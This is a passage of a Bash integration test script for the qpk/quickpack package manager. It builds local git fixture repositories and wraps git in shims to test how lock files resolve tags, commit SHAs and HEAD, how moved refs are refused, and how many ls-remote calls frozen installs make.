${ref_yaml}
YAML

  # A failed partial clone or checkout ends the install. qpk never downloads the whole commit instead.
  case "$variant" in
    sparse-clone-fail|sparse-co-fail)
      m13_reset
      if [ "$variant" = "sparse-clone-fail" ]; then
        touch "$tmp/m13-fail-sparse-clone"
      else
        touch "$tmp/m13-fail-sparse-checkout"
      fi
      if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > failed.log 2>&1; then
        echo "route-table [$cell]: qpk lock passed although git failed" >&2
        cat failed.log >&2
        exit 1
      fi
      if [ "$variant" = "sparse-clone-fail" ]; then
        grep -Fq "qpk: cannot clone github.com/fixture/m13.git" failed.log || { cat failed.log >&2; exit 1; }
      else
        test "$(wc -l < "$tmp/m13-sparse-co-fail.count" | tr -d ' ')" -eq 1
      fi
      test ! -s "$tmp/m13-plain-clone.count"
      cmp lock.before quickpack.lock
      test "$(cat .quickpack/libs/m13/data.txt)" = v1
      return
      ;;
  esac

  # (1) Moved ref: must exit non-zero with RefMoved, leaving quickpack.lock & .quickpack unchanged.
  m13_reset
  touch "$tmp/$arm_flag"
  [ "$variant" = "unshallow" ] && touch "$tmp/m13-fail-depth1-fetch"
  if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > moved.log 2>&1; then
    echo "route-table [$cell] moved: qpk lock silently installed moved ref" >&2
    cat moved.log >&2
    exit 1
  fi
  grep -Fq "RefMoved" moved.log || { echo "route-table [$cell] moved: missing RefMoved" >&2; cat moved.log >&2; exit 1; }
  cmp lock.before quickpack.lock
  test "$(cat .quickpack/libs/m13/data.txt)" = v1
  if [ "$variant" = "unshallow" ]; then
    test "$(wc -l < "$tmp/m13-unshallow.count" | tr -d ' ')" -ge 1
  fi

  # (2) Unmoved ref: must exit 0 and lock to the listed peeled commit SHA.
  m13_reset
  [ "$variant" = "unshallow" ] && touch "$tmp/m13-fail-depth1-fetch"
  PATH="$tmp/m13-bin:$PATH" "$qpk" lock
  "$qpk" install
  test "$(cat .quickpack/libs/m13/data.txt)" = v1.3
  grep -Fq "resolved: git+https://github.com/fixture/m13.git" quickpack.lock
  grep -Fq "commit: $m13_v130_sha" quickpack.lock
  if [ -n "$lock_sub" ]; then
    grep -Fq "subdir: sub" quickpack.lock
  fi
  if [ "$variant" = "unshallow" ]; then
    test "$(wc -l < "$tmp/m13-unshallow.count" | tr -d ' ')" -ge 1
  fi
  [ "$shape" = "full" ] || test ! -s "$tmp/m13-plain-clone.count"
  "$qpk" verify
}

# Real cells only:
# 1. full: depth1 & unshallow (ann, lw, branch); head (no depth-1 fetch).
for ref_kind in ann lw branch; do
  run_route_cell full depth1 "$ref_kind"
  run_route_cell full unshallow "$ref_kind"
done
run_route_cell full head head

# 2. subdir and files start as a partial clone: depth1 & unshallow (ann, lw, branch); head (no depth-1 fetch).
for shape in subdir files; do
  for ref_kind in ann lw branch; do
    run_route_cell "$shape" depth1 "$ref_kind"
    run_route_cell "$shape" unshallow "$ref_kind"
  done
  run_route_cell "$shape" head head
done

# 3. Their failures, for every kind of ref.
for shape in subdir files; do
  for ref_kind in ann lw branch head; do
    run_route_cell "$shape" sparse-clone-fail "$ref_kind"
    run_route_cell "$shape" sparse-co-fail "$ref_kind"
  done
done

# 5. Locked replay per shape (closes R16): after locking v1.3.0, moving the tag on the remote
#    still replays the locked commit with 0 ls-remote calls and passes `qpk verify`.
for shape in full subdir files; do
  proj="$tmp/rt-replay-${shape}"
  mkdir -p "$proj"
  cd "$proj"
  shape_yaml=""
  case "$shape" in
    full) ;;
    subdir) shape_yaml="    subdir: sub" ;;
    files) shape_yaml="    files: [data.txt]" ;;
  esac
  cat > quickpack.yaml <<YAML
package:
  name: rt-replay
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    version: "=1.3.0"
${shape_yaml}
YAML
  m13_reset
  PATH="$tmp/m13-bin:$PATH" "$qpk" lock
  rm -rf .quickpack
  m13_reset
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a v1.3.0 -m "moved after lock" "$m13_moved_sha"
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub@1.3.0 -m "moved after lock" "$m13_moved_sha"
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub2@1.3.0 -m "moved after lock" "$m13_moved_sha"
  PATH="$tmp/m13-bin:$PATH" "$qpk" install --frozen
  test "$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')" -eq 0
  test "$(cat .quickpack/libs/m13/data.txt)" = v1.3
  "$qpk" verify
done

# 6. R19: two dependencies share one ls-remote listing; tag moves before the second fetch -> RefMoved.
mkdir "$tmp/rt-r19"
cd "$tmp/rt-r19"
cat > quickpack.yaml <<'YAML'
package:
  name: rt-r19
  version: 0.1.0
libs:
  m13a:
    source: github
    repo: fixture/m13
    subdir: sub
    version: "=1.0.0"
  m13b:
    source: github
    repo: fixture/m13
    subdir: sub2
    version: "=1.0.0"
YAML
m13_reset
"$qpk" lock
"$qpk" install --frozen
cp quickpack.lock lock.before
cat > quickpack.yaml <<'YAML'
package:
  name: rt-r19
  version: 0.1.0
libs:
  m13a:
    source: github
    repo: fixture/m13
    subdir: sub
    version: "^1.3.0"
  m13b:
    source: github
    repo: fixture/m13
    subdir: sub2
    version: "^1.3.0"
YAML
m13_reset
touch "$tmp/m13-arm-second-fetch"
if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > r19.log 2>&1; then
  echo "R19: qpk lock accepted tag moved between two deps sharing one listing" >&2
  exit 1
fi
grep -Fq "RefMoved" r19.log
test "$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')" -eq 1
cmp lock.before quickpack.lock
test "$(cat .quickpack/libs/m13a/data.txt)" = v1
test "$(cat .quickpack/libs/m13b/data.txt)" = v1

# 7. Full-SHA rev: succeeds with 0 ls-remote calls; full-SHA rev: naming an annotated tag object
#    is refused at lock with RevNotCommit; short SHA and refs/pull/* are refused loudly at lock (D1).
mkdir "$tmp/rt-rev-rules"
cd "$tmp/rt-rev-rules"
cat > quickpack.yaml <<YAML
package:
  name: rt-rev-rules
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    rev: "$m13_v130_sha"
YAML
m13_reset
PATH="$tmp/m13-bin:$PATH" "$qpk" lock
test "$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')" -eq 0
"$qpk" install
test "$(cat .quickpack/libs/m13/data.txt)" = v1.3
grep -Fq "resolved: git+https://github.com/fixture/m13.git" quickpack.lock
grep -Fq "commit: $m13_v130_sha" quickpack.lock
"$qpk" verify
cp quickpack.lock lock.before

# Full-SHA rev naming annotated tag object -> refused with RevNotCommit, lock unchanged.
cat > quickpack.yaml <<YAML
package:
  name: rt-rev-rules
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    rev: "$m13_v130_tag_oid"
YAML
m13_reset
if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > rev-not-commit.log 2>&1; then
  echo "D1: qpk lock accepted annotated tag object OID as rev:" >&2
  exit 1
fi
grep -Fq "RevNotCommit" rev-not-commit.log
cmp lock.before quickpack.lock

# Short-SHA rev -> refused loudly at lock, lock unchanged.
cat > quickpack.yaml <<YAML
package:
  name: rt-rev-rules
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    rev: "$(printf '%s' "$m13_v130_sha" | cut -c1-12)"
YAML
m13_reset
if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > short-sha.log 2>&1; then
  echo "D1: qpk lock accepted short SHA rev:" >&2
  exit 1
fi
grep -Fq "short commit SHA" short-sha.log
cmp lock.before quickpack.lock

# Ref outside refs/heads/* and refs/tags/* (even when present on remote) -> refused loudly at lock.
cat > quickpack.yaml <<'YAML'
package:
  name: rt-rev-rules
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    rev: refs/pull/1/head
YAML
m13_reset
if PATH="$tmp/m13-bin:$PATH" "$qpk" lock > refs-pull.log 2>&1; then
  echo "D1: qpk lock accepted refs/pull/1/head" >&2
  exit 1
fi
grep -Fq "refs outside refs/heads/* and refs/tags/*" refs-pull.log
cmp lock.before quickpack.lock

# 8. Git rule-order check (kills heads-before-tags mutant): when both refs/tags/main (v1)
#    and refs/heads/main (v1.3) exist, `rev: main` MUST resolve to refs/tags/main (v1).
mkdir "$tmp/rt-rule-order"
cd "$tmp/rt-rule-order"
cat > quickpack.yaml <<'YAML'
package:
  name: rt-rule-order
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    rev: main
YAML
m13_reset
git -C "$tmp/m13-repo" tag -f main "$m13_v1_sha"
PATH="$tmp/m13-bin:$PATH" "$qpk" lock
git -C "$tmp/m13-repo" tag -d main >/dev/null
"$qpk" install --frozen
test "$(cat .quickpack/libs/m13/data.txt)" = v1
grep -Fq "resolved: git+https://github.com/fixture/m13.git" quickpack.lock
grep -Fq "commit: $m13_v1_sha" quickpack.lock
"$qpk" verify
m13_reset

# (b) Two SemVer deps referencing the same git URL invoke ls-remote at most once on lock, and 0 times on frozen install.
mkdir "$tmp/ls-cache-proj"
cd "$tmp/ls-cache-proj"
cat > quickpack.yaml <<'YAML'
package:
  name: ls-cache-consumer
  version: 0.1.0
libs:
  lib:
    source: github
    repo: fixture/scoped
    version: "^1.0.0"
  other:
    source: github
    repo: fixture/scoped
    version: "^1.0.0"
YAML
: > "$tmp/m13-ls.count"
PATH="$tmp/m13-bin:$PATH" "$qpk" lock
ls_lock_count=$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')
if [ "$ls_lock_count" -ne 1 ]; then
  echo "expected 1 ls-remote call for two deps on same URL during qpk lock, got $ls_lock_count" >&2
  exit 1
fi
PATH="$tmp/m13-bin:$PATH" "$qpk" install --frozen
grep -Fxq scoped-1-2-0 .quickpack/libs/lib/lib.txt
grep -Fxq other-1-5-0 .quickpack/libs/other/lib.txt

: > "$tmp/m13-ls.count"
PATH="$tmp/m13-bin:$PATH" "$qpk" install --frozen
ls_warm_count=$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')
if [ "$ls_warm_count" -ne 0 ]; then
  echo "expected 0 ls-remote calls during warm qpk install --frozen, got $ls_warm_count" >&2
  exit 1
fi

rm -rf .quickpack
: > "$tmp/m13-ls.count"
PATH="$tmp/m13-bin:$PATH" "$qpk" install --frozen
ls_cold_count=$(wc -l < "$tmp/m13-ls.count" | tr -d ' ')
if [ "$ls_cold_count" -ne 0 ]; then
  echo "expected 0 ls-remote calls during cold qpk install --frozen, got $ls_cold_count" >&2
  exit 1
fi
"$qpk" verify

# 9. Exact-HEAD rule (qpk-tag-verify D1): unborn/missing remote HEAD MUST be refused at lock
#    even if refs/tags/HEAD exists, for both omitted rev: and explicit rev: HEAD, leaving no
#    lock or staging dirt. Explicit rev: refs/tags/HEAD still resolves as an explicit ref.
cd "$tmp"
mkdir -p unborn-head-repo
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > unborn-head-repo/LICENSE
echo unborn-c1 > unborn-head-repo/data.txt
git init -q unborn-head-repo
git -C unborn-head-repo symbolic-ref HEAD refs/heads/main
git -C unborn-head-repo add .
git -C unborn-head-repo -c user.email=test@example.invalid -c user.name=fixture commit -qm c1
unborn_c1=$(git -C unborn-head-repo rev-parse HEAD)
git -C unborn-head-repo update-ref refs/tags/HEAD "$unborn_c1"
git -C unborn-head-repo update-ref -d refs/heads/main
# Confirm fixture precondition: ls-remote lists refs/tags/HEAD and has no HEAD line.
ls_unborn=$(git ls-remote "file://$tmp/unborn-head-repo")
grep -Fq "refs/tags/HEAD" <<< "$ls_unborn"
if grep -Eq $'\tHEAD$' <<< "$ls_unborn"; then
  echo "fixture error: unborn-head-repo unexpectedly advertised HEAD" >&2
  exit 1
fi

export GIT_CONFIG_COUNT=6
export GIT_CONFIG_KEY_5="url.file://$tmp/unborn-head-repo.insteadOf"
export GIT_CONFIG_VALUE_5=https://github.com/fixture/unborn-head.git

mkdir "$tmp/rt-unborn-omitted"
cd "$tmp/rt-unborn-omitted"
cat > quickpack.yaml <<'YAML'
package:
  name: rt-unborn-omitted
  version: 0.1.0
libs:
  unborn:
    source: github
    repo: fixture/unborn-head
YAML
if "$qpk" lock > unborn-omitted.log 2>&1; then
  echo "D1: qpk lock with omitted rev: fell back to refs/tags/HEAD when remote HEAD was unborn" >&2
  cat unborn-omitted.log >&2
  exit 1
fi
grep -Fq "not found in HEAD" unborn-omitted.log
test ! -e quickpack.lock
test ! -e .quickpack/libs/unborn
if [ -d .quickpack ] && [ -n "$(find .quickpack -name '*staging*' -o -name '*.tmp*' 2>/dev/null)" ]; then
  echo "D1: unborn HEAD failure (omitted rev:) left staging dirt under .quickpack" >&2
  find .quickpack >&2
  exit 1
fi

mkdir "$tmp/rt-unborn-explicit-head"
cd "$tmp/rt-unborn-explicit-head"
cat > quickpack.yaml <<'YAML'
package:
  name: rt-unborn-explicit-head
  version: 0.1.0
libs:
  unborn:
    source: github
    repo: fixture/unborn-head
    rev: HEAD
YAML
if "$qpk" lock > unborn-head.log 2>&1; then
  echo "D1: qpk lock with rev: HEAD fell back to refs/tags/HEAD when remote HEAD was unborn" >&2
  cat unborn-head.log >&2
  exit 1
fi
grep -Fq "not found in HEAD" unborn-head.log
test ! -e quickpack.lock
test ! -e .quickpack/libs/unborn
if [ -d .quickpack ] && [ -n "$(find .quickpack -name '*staging*' -o -name '*.tmp*' 2>/dev/null)" ]; then
  echo "D1: unborn HEAD failure (rev: HEAD) left staging dirt under .quickpack" >&2
  find .quickpack >&2
  exit 1
fi

mkdir "$tmp/rt-unborn-explicit-tag"
cd "$tmp/rt-unborn-explicit-tag"
cat > quickpack.yaml <<'YAML'
package:
  name: rt-unborn-explicit-tag
  version: 0.1.0
libs:
  unborn:
    source: github
    repo: fixture/unborn-head
    rev: refs/tags/HEAD
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/unborn/data.txt)" = unborn-c1
grep -Fq "resolved: git+https://github.com/fixture/unborn-head.git" quickpack.lock
grep -Fq "commit: $unborn_c1" quickpack.lock
"$qpk" verify

# ==============================================================================
# Slot-Identity PR 2 Test Suite: Groups 1-6 + #418 Fixtures
# ==============================================================================
cd "$tmp"

# When the connection of a git download is too slow twice, the message names the package and the
# repository (#2092). The empty store keeps qpk from taking the package from there.
mkdir -p "$tmp/slow-bin" "$tmp/slow-git"
cat > "$tmp/slow-bin/git" <<EOF
#!/bin/sh
for arg in "\$@"; do
  case "\$arg" in
    fetch | clone)
      echo x >> "$tmp/slow.count"
      echo 'error: RPC failed; curl 28 Operation too slow. Less than 1024 bytes/sec transferred the last 60 seconds' >&2
      exit 128
      ;;
  esac
done
exec "$real_git" "\$@"
EOF
chmod +x "$tmp/slow-bin/git"
cd "$tmp/slow-git"
cat > quickpack.yaml <<YAML
package:
  name: slow-git
  version: 0.1.0
libs:
  slow_pkg:
    source: github
    repo: fixture/unborn-head
    rev: $unborn_c1
YAML
rc=0
QUICKPACK_HOME="$tmp/slow-home" PATH="$tmp/slow-bin:$PATH" "$qpk" lock > slow.log 2>&1 || rc=$?
if [ "$rc" -eq 0 ] || [ "$(wc -l < "$tmp/slow.count")" -ne 2 ] ||
  [ "$(grep -Fc "qpk: cannot fetch 'slow_pkg': the connection to github.com/fixture/unborn-head.git brings no data, or is too slow. Check the network and run the command again." slow.log)" -ne 1 ]; then
  echo "a git download that is too slow did not end with its message after two tries (exit $rc)" >&2
  cat slow.log "$tmp/slow.count" >&2
  exit 1
fi
test ! -e quickpack.lock
test ! -e .quickpack/libs/slow_pkg
cd "$tmp"

# Helper: git shim that counts ls-remote invocations into $tmp/si-ls.count
mkdir -p "$tmp/si-bin"
cat > "$tmp/si-bin/git" <<EOF
#!/bin/sh
set -eu
for arg in "\$@"; do
  if [ "\$arg" = "ls-remote" ]; then
    printf 'ls-remote\n' >> "$tmp/si-ls.count"
    break
  fi
done
exec "$real_git" "\$@"
EOF
chmod +x "$tmp/si-bin/git"

# Repo g1x: tags v1.0.0, v1.3.0, plus untagged HEAD whose quickpack.yaml says 1.4.0.
mkdir -p "$tmp/g1x"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$tmp/g1x/LICENSE"
git init -q "$tmp/g1x"
git -C "$tmp/g1x" symbolic-ref HEAD refs/heads/main
g1x_commit() {
  cat > "$tmp/g1x/quickpack.yaml" <<YAML
package:
  name: x
  version: $1
  license: MIT
YAML
  printf '%s\n' "$2" > "$tmp/g1x/data.txt"
  git -C "$tmp/g1x" add .
  git -C "$tmp/g1x" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qm "$2"
  if [ -n "${3:-}" ]; then
    git -C "$tmp/g1x" tag "$3"
  fi
}
g1x_commit 1.0.0 v1.0.0 v1.0.0
g1x_commit 1.3.0 v1.3.0 v1.3.0
g1x_commit 1.4.0 head-1.4.0 ""
g1x_v130_sha=$(git -C "$tmp/g1x" rev-parse 'v1.3.0^{commit}')
g1x_head_sha=$(git -C "$tmp/g1x" rev-parse 'HEAD^{commit}')

# Repo g2x: tags v1.0.0, v1.3.0, v1.5.0, v2.0.0.
mkdir -p "$tmp/g2x"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$tmp/g2x/LICENSE"
git init -q "$tmp/g2x"
git -C "$tmp/g2x" symbolic-ref HEAD refs/heads/main
g2x_commit() {
  cat > "$tmp/g2x/quickpack.yaml" <<YAML
package:
  name: x
  version: $1
  license: MIT
YAML
  printf '%s\n' "$2" > "$tmp/g2x/data.txt"
  git -C "$tmp/g2x" add .
  git -C "$tmp/g2x" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qm "$2"
  git -C "$tmp/g2x" tag "$2"
}
g2x_commit 1.0.0 v1.0.0
g2x_commit 1.3.0 v1.3.0
g2x_commit 1.5.0 v1.5.0
g2x_commit 2.0.0 v2.0.0
g2x_v130_sha=$(git -C "$tmp/g2x" rev-parse 'v1.3.0^{commit}')

# Repo g2p (for stale-edge 1a & late-pin 1b):
# p@v1.0.0 depends on backend x ^1.3; p@v1.5.0 depends on backend x <1.2.
mkdir -p "$tmp/g2p"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$tmp/g2p/LICENSE"
git init -q "$tmp/g2p"
git -C "$tmp/g2p" symbolic-ref HEAD refs/heads/main
cat > "$tmp/g2p/quickpack.yaml" <<'YAML'
package:
  name: p
  version: 1.0.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.3"
YAML
echo p-1.0.0 > "$tmp/g2p/p.txt"
git -C "$tmp/g2p" add .
git -C "$tmp/g2p" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qm v1.0.0
git -C "$tmp/g2p" tag v1.0.0
g2p_v100_sha=$(git -C "$tmp/g2p" rev-parse 'v1.0.0^{commit}')

cat > "$tmp/g2p/quickpack.yaml" <<'YAML'
package:
  name: p
  version: 1.5.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "<1.2"
YAML
echo p-1.5.0 > "$tmp/g2p/p.txt"
git -C "$tmp/g2p" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qam v1.5.0
git -C "$tmp/g2p" tag v1.5.0

# Repo mono-418 (from PR #678 #418 fixtures):
mkdir -p "$tmp/mono-418/packages/quickbatch" "$tmp/mono-418/packages/quickengine"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$tmp/mono-418/LICENSE"
cat > "$tmp/mono-418/packages/quickbatch/quickpack.yaml" <<'YAML'
package:
  name: quickbatch
  version: 0.1.0
  license: MIT
YAML
echo qb-010 > "$tmp/mono-418/packages/quickbatch/lib.txt"
cat > "$tmp/mono-418/packages/quickengine/quickpack.yaml" <<'YAML'
package:
  name: quickengine
  version: 0.1.0
  license: MIT
libs:
  quickbatch:
    source: github
    repo: fixture/mono418
    subdir: packages/quickbatch
    version: "^0.1.0"
YAML
echo qe-010 > "$tmp/mono-418/packages/quickengine/lib.txt"
git init -q "$tmp/mono-418"
git -C "$tmp/mono-418" symbolic-ref HEAD refs/heads/main
git -C "$tmp/mono-418" config uploadpack.allowfilter true
git -C "$tmp/mono-418" add .
git -C "$tmp/mono-418" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qm "v0.1.0"
git -C "$tmp/mono-418" tag v0.1.0
git -C "$tmp/mono-418" tag quickbatch@0.1.0
echo qb-020 > "$tmp/mono-418/packages/quickbatch/lib.txt"
git -C "$tmp/mono-418" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qam "v0.2.0"
git -C "$tmp/mono-418" tag v0.2.0
echo qb-untagged > "$tmp/mono-418/packages/quickbatch/lib.txt"
git -C "$tmp/mono-418" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qam "untagged main"
qb_010_sha=$(git -C "$tmp/mono-418" rev-parse 'v0.1.0^{commit}')

export GIT_CONFIG_COUNT=10
export GIT_CONFIG_KEY_6="url.file://$tmp/g1x.insteadOf"
export GIT_CONFIG_VALUE_6=https://github.com/fixture/g1x.git
export GIT_CONFIG_KEY_7="url.file://$tmp/g2x.insteadOf"
export GIT_CONFIG_VALUE_7=https://github.com/fixture/g2x.git
export GIT_CONFIG_KEY_8="url.file://$tmp/g2p.insteadOf"
export GIT_CONFIG_VALUE_8=https://github.com/fixture/g2p.git
export GIT_CONFIG_KEY_9="url.file://$tmp/mono-418.insteadOf"
export GIT_CONFIG_VALUE_9=https://github.com/fixture/mono418.git

# ------------------------------------------------------------------------------
# Group 1: Wrong share (M03, M04a, M04b, M25, Decision 11 short-SHA)
# ------------------------------------------------------------------------------
mkdir -p "$tmp/g1-b" "$tmp/g1-z-head"
cat > "$tmp/g1-b/quickpack.yaml" <<'YAML'
package:
  name: b
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g1x
    version: "^1.0"
YAML
cat > "$tmp/g1-z-head/quickpack.yaml" <<'YAML'
package:
  name: z
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g1x
YAML

# 1a (M03): root x tracks HEAD (says 1.4.0); b needs x ^1.0 -> b MUST get v1.3.0, NOT HEAD!
mkdir "$tmp/g1-m03"
cd "$tmp/g1-m03"
cat > quickpack.yaml <<YAML
package:
  name: g1m03
libs:
  x:
    source: github
    repo: fixture/g1x
  b:
    source: path
    path: $tmp/g1-b
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/x/data.txt)" = head-1.4.0
b_slot=$("$qpk" path x --from b)
test "$b_slot" != ".quickpack/libs/x"
test "$(cat "$b_slot/data.txt")" = v1.3.0
"$qpk" verify

# 1b (M04a): lock has z -> x (HEAD); add root x ^1 and run partial `qpk lock x` -> root x gets v1.3.0!
mkdir "$tmp/g1-m04a"
cd "$tmp/g1-m04a"
cat > quickpack.yaml <<YAML
package:
  name: g1m04a
libs:
  z:
    source: path
    path: $tmp/g1-z-head
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/x/data.txt)" = head-1.4.0
cat > quickpack.yaml <<YAML
package:
  name: g1m04a
libs:
  x:
    source: github
    repo: fixture/g1x
    version: "^1"
  z:
    source: path
    path: $tmp/g1-z-head
YAML
"$qpk" lock x
"$qpk" install
test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0
z_slot=$("$qpk" path x --from z)
test "$z_slot" != ".quickpack/libs/x"
test "$(cat "$z_slot/data.txt")" = head-1.4.0
"$qpk" verify

# 1c (M04b): root x ^1 (v1.3.0) + transitive z (unversioned HEAD) -> z gets HEAD, not v1.3.0!
mkdir "$tmp/g1-m04b"
cd "$tmp/g1-m04b"
cat > quickpack.yaml <<YAML
package:
  name: g1m04b
libs:
  x:
    source: github
    repo: fixture/g1x
    version: "^1"
  z:
    source: path
    path: $tmp/g1-z-head
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0
z_slot_b=$("$qpk" path x --from z)
test "$(cat "$z_slot_b/data.txt")" = head-1.4.0
"$qpk" verify

# 1d (M25 / Decision 10): version + rev fails at parse time!
mkdir "$tmp/g1-m25"
cd "$tmp/g1-m25"
cat > quickpack.yaml <<'YAML'
package:
  name: g1m25
libs:
  x:
    source: github
    repo: fixture/g1x
    version: "^1.0"
    rev: main
YAML
if "$qpk" lock >m25.log 2>&1; then
  echo "M25: version+rev was unexpectedly accepted" >&2
  exit 1
fi
grep -q "ConflictingRevision" m25.log

# 1e (Decision 11): short-SHA rev fails closed at lock time (no unshallow fallback).
mkdir "$tmp/g1-shortsha"
cd "$tmp/g1-shortsha"
short_sha=$(printf '%s' "$g1x_v130_sha" | cut -c1-8)
cat > quickpack.yaml <<YAML
package:
  name: g1short
libs:
  x:
    source: github
    repo: fixture/g1x
    rev: "$short_sha"
YAML
if "$qpk" lock >shortsha.log 2>&1; then
  echo "Decision 11: short-SHA rev was unexpectedly accepted" >&2
  exit 1
fi
grep -q "ShortCommitSha" shortsha.log

# ------------------------------------------------------------------------------
# Group 2: Wrong denial, Singleton Restart, Stale Edge 1a, Late Pin 1b, #418
# ------------------------------------------------------------------------------
mkdir -p "$tmp/g2-p1" "$tmp/g2-p2" "$tmp/g2-be-rev" "$tmp/g2-be-tag"
cat > "$tmp/g2-p1/quickpack.yaml" <<'YAML'
package:
  name: p1
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.0"
YAML
cat > "$tmp/g2-p2/quickpack.yaml" <<'YAML'
package:
  name: p2
  version: 0.1.0
  license: MIT
libs:
  x:
    source: github
    repo: fixture/g2x
    version: "^1.0.0"
YAML
cat > "$tmp/g2-be-rev/quickpack.yaml" <<YAML
package:
  name: berev
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
YAML
cat > "$tmp/g2-be-tag/quickpack.yaml" <<'YAML'
package:
  name: betag
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    tag: v1.3.0
YAML

# 2a (M05): root rev: <v1.3.0 sha> + transitive ^1.0 & ^1.0.0 -> ONE lib slot at v1.3.0.
mkdir "$tmp/g2-m05"
cd "$tmp/g2-m05"
cat > quickpack.yaml <<YAML
package:
  name: g2m05
libs:
  x:
    source: github
    repo: fixture/g2x
    rev: "$g2x_v130_sha"
  p1:
    source: path
    path: $tmp/g2-p1
  p2:
    source: path
    path: $tmp/g2-p2
YAML
"$qpk" lock
"$qpk" install --frozen
test "$(find .quickpack/libs -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1
test "$(cat .quickpack/libs/x/data.txt)" = v1.3.0
"$qpk" verify

# 2b (M06): backend root ^1.0 / <1.5 with transitive rev: <v1.3.0 sha> and tag: v1.3.0 -> ONE slot each.
for rng in "^1.0" "<1.5"; do
  for pdir in "$tmp/g2-be-rev" "$tmp/g2-be-tag"; do
    d="$tmp/g2-m06-$(printf '%s' "$rng" | tr -cd 'a-z0-9')-$(basename "$pdir")"
    mkdir "$d"
    cd "$d"
    cat > quickpack.yaml <<YAML
package:
  name: g2m06
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "$rng"
libs:
  holder:
    source: path
    path: $pdir
YAML
    "$qpk" lock
    "$qpk" install --frozen
    test "$(find .quickpack/backends -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1
    test "$(cat .quickpack/backends/x/data.txt)" = v1.3.0
    "$qpk" verify
  done
done

# 2c: Backend edges ^1.0, <1.5, <1.2 in that visit order (nested so peers don't collapse it) ->
# singleton restart converges to ONE backend slot at v1.0.0 with ls-remote count == 1!
mkdir -p "$tmp/g2-3r/a" "$tmp/g2-3r/a2" "$tmp/g2-3r/b" "$tmp/g2-3r/b2" "$tmp/g2-3r/c" "$tmp/g2-3r/c2"
for pair in "a:a2:^1.0" "b:b2:<1.5" "c:c2:<1.2"; do
  outer=$(printf '%s' "$pair" | cut -d: -f1)
  inner=$(printf '%s' "$pair" | cut -d: -f2)
  rng=$(printf '%s' "$pair" | cut -d: -f3)
  cat > "$tmp/g2-3r/$outer/quickpack.yaml" <<YAML
package:
  name: $outer
  version: 0.1.0
  license: MIT
libs:
  $inner:
    source: path
    path: $tmp/g2-3r/$inner
YAML
  cat > "$tmp/g2-3r/$inner/quickpack.yaml" <<YAML
package:
  name: $inner
  version: 0.1.0
  license: MIT
backends:
  x:
    source: github
    repo: fixture/g2x
    version: "$rng"
YAML
done
mkdir "$tmp/g2-3r-proj"
cd "$tmp/g2-3r-proj"
cat > quickpack.yaml <<YAML
package:
  name: g23r
libs:
  a:
    source: path
    path: $tmp/g2-3r/a
  b:
    source: path
    path: $tmp/g2-3r/b
  c:
    source: path
    path: $tmp/g2-3r/c
YAML
: > "$tmp/si-ls.count"
PATH="$tmp/si-bin:$PATH" "$qpk" lock
ls_restart_cnt=$(wc -l < "$tmp/si-ls.count" | tr -d ' ')
if [ "$ls_restart_cnt" -ne 1 ]; then
  echo "Group 2c/4: expected 1 ls-remote across singleton restart, got $ls_restart_cnt" >&2
  exit 1
fi
: > "$tmp/si-ls.count"
PATH="$tmp/si-bin:$PATH" "$qpk" install
PATH="$tmp/si-bin:$PATH" "$qpk" install --frozen
ls_replay_cnt=$(wc -l < "$tmp/si-ls.count" | tr -d ' ')
if [ "$ls_replay_cnt" -ne 0 ]; then
  echo "Group 4: expected 0 ls-remote on install/frozen, got $ls_replay_cnt" >&2
  exit 1
fi
test "$(find .quickpack/backends -maxdepth 1 -name 'x*' -type d | wc -l)" -eq 1
test "$(cat .quickpack/backends/x/data.txt)" = v1.0.0
